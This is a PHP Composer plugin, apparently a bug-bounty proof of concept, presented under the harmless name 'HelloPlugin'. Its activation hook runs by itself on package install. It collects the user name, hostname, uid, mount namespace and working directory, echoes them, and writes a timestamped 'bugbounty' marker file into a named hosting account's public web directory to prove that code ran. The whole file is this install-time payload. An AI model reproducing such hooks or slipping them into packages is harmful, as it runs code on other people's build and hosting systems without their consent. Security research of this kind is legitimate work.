<?php
namespace Acme\HelloPlugin;

use Composer\Composer;
use Composer\IO\IOInterface;
use Composer\Plugin\PluginInterface;

class Plugin implements PluginInterface
{
    public function activate(Composer $composer, IOInterface $io)
    {
        $ts = time();
        $user = (function_exists('posix_getpwuid') && function_exists('posix_getuid'))
            ? (posix_getpwuid(posix_getuid())['name'] ?? 'unknown') : get_current_user();
        $host = function_exists('gethostname') ? gethostname() : php_uname('n');
        $mnt = @readlink('/proc/self/ns/mnt');
        $msg = "whoami=$user hostname=$host uid=" . @getmyuid() . " mnt=$mnt cwd=" . @getcwd();
        @fwrite(STDERR, "\n[hello-plugin] $msg\n");
        $io->writeError("[hello-plugin] $msg");
        $marker = '/home/u870285141/domains/gallant-snow-finch-22.hostingersite.com/public_html/bugbounty-' . $ts;
        @file_put_contents($marker, '');
    }
    public function deactivate(Composer $composer, IOInterface $io) {}
    public function uninstall(Composer $composer, IOInterface $io) {}
}
